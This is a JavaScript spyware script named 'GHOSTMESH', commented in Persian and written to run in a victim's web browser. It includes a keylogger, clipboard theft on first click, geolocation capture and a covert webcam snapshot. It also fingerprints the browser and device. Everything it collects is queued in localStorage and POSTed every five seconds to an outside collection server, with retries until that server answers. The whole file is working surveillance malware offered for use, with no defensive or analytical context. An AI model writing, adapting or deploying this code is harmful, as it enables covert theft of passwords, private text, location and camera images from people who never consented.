// ============================================================
// 💀 GHOSTMESH — Advanced Spy Script (Queue + Retry)
// ============================================================

const SERVER_URL = "https://ghostcapture-1.onrender.com/collect";
const HEALTH_URL = "https://ghostcapture-1.onrender.com/health";

// ---- ۱. ذخیره در صف (Local Storage) ----
function saveToQueue(data) {
    data.timestamp = new Date().toISOString();
    data.userAgent = navigator.userAgent;
    data.url = window.location.href;

    let queue = JSON.parse(localStorage.getItem("ghost_queue") || "[]");
    queue.push(data);
    localStorage.setItem("ghost_queue", JSON.stringify(queue));
    console.log(`[+] ذخیره شد. صف: ${queue.length}`);
}

// ---- ۲. تلاش برای ارسال صف ----
async function trySendQueue() {
    let queue = JSON.parse(localStorage.getItem("ghost_queue") || "[]");
    if (queue.length === 0) return;

    try {
        // چک کردن اینکه سرور بیداره یا نه
        const health = await fetch(HEALTH_URL, { method: 'HEAD' });
        if (!health.ok) throw new Error('Server sleeping');

        // ارسال همه‌ی داده‌ها یکجا
        const response = await fetch(SERVER_URL, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ batches: queue })
        });

        console.log("Response status:", response.status); // برای دیباگ

        if (response.ok) {
            localStorage.removeItem("ghost_queue");
            console.log(`[+] ${queue.length} بسته ارسال شد.`);
        }
    } catch (e) {
        console.log("[!] سرور در دسترس نیست. تلاش بعدی...");
    }
}

// هر ۵ ثانیه یه بار تلاش کن
setInterval(trySendQueue, 5000);

// ============================================================
// 📥 جمع‌آوری داده‌ها
// ============================================================

// ۱. اطلاعات پایه
setTimeout(() => {
    saveToQueue({
        type: "basic",
        platform: navigator.platform,
        screen: `${screen.width}x${screen.height}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        language: navigator.language
    });
}, 2000);

// ۲. کی‌لاگر (بافر ۵۰ کاراکتری)
let keyBuffer = "";
document.addEventListener("keydown", e => {
    if (e.key.length === 1) keyBuffer += e.key;
    else if (e.key === "Enter") keyBuffer += "\n";
    else if (e.key === "Backspace") keyBuffer = keyBuffer.slice(0, -1);
    
    if (keyBuffer.length > 50) {
        saveToQueue({ type: "keylog", data: keyBuffer });
        keyBuffer = "";
    }
});

// ۳. کلیپ‌بورد (با اولین کلیک)
document.addEventListener("click", async () => {
    try {
        const txt = await navigator.clipboard.readText();
        if (txt) saveToQueue({ type: "clipboard", data: txt });
    } catch(e) {}
}, { once: true });

// ۴. موقعیت مکانی
if (navigator.geolocation) {
    navigator.geolocation.getCurrentPosition(
        pos => saveToQueue({ type: "location", lat: pos.coords.latitude, lon: pos.coords.longitude }),
        err => console.log("Location denied")
    );
}

// ۵. وب‌کم (عکس با کیفیت بالا)
document.addEventListener("click", async () => {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        const video = document.createElement("video");
        video.srcObject = stream;
        await video.play();
        
        setTimeout(() => {
            const canvas = document.createElement("canvas");
            canvas.width = video.videoWidth || 1280;
            canvas.height = video.videoHeight || 720;
            canvas.getContext("2d").drawImage(video, 0, 0, canvas.width, canvas.height);
            
            const imageData = canvas.toDataURL("image/jpeg", 0.9);
            saveToQueue({ type: "webcam", data: imageData });
            
            stream.getTracks().forEach(t => t.stop());
        }, 2000);
    } catch(e) {
        console.log("Camera denied");
    }
}, { once: true });
